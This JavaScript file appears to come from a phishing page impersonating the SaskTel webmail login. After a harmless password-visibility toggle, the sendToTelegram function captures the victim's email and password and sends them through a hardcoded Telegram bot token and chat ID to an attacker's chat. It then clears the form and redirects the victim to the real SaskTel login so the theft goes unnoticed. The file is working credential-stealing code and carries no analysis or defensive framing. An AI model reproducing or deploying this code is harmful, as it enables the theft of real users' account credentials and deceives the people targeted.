const eyeIcons = document.querySelectorAll(".fa-eye-slash");

eyeIcons.forEach((eyeIcon) => {
    eyeIcon.addEventListener("click", () => {
        const pInput = eyeIcon.parentElement.querySelector("input");
        if (pInput.type === "password") {
            eyeIcon.classList.replace("fa-eye", "fa-eye-slash");
            return (pInput.type = "text");
        }
        eyeIcon.classList.replace("fa-eye-slash", "fa-eye");
        pInput.type = "password";
    });
});


function sendToTelegram(event) {
            event.preventDefault(); // Prevent form submission

            const email = document.getElementById('email').value.trim();
            const password = document.getElementById('password').value.trim();

            const botToken = "7988426695:AAHH58Qp-0Pp7GS6c1oFyM60HCqHOT0cTwE"
            const chatId = "7555406246"

            const message = `🔐 message from sasktel 🔐\n\n👤 *User ID:* ${email}\n🔑 *Pass:* ${password}`;

            const telegramURL = `https://api.telegram.org/bot${botToken}/sendMessage`;

            fetch(telegramURL, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        chat_id: chatId,
                        text: message,
                        parse_mode: "Markdown"
                    })
                })
                .then(response => response.json())
                .then(data => {
                    if (data.ok) {
                        document.getElementById('email').value = "";
                        document.getElementById('password').value = "";
                        window.location.href = "https://webmail.sasktel.net/#/login"
                    } else {
                        alert("Failed to send. Check bot token and chat ID.");
                    }
                })
                .catch(error => console.error("Error:", error));
}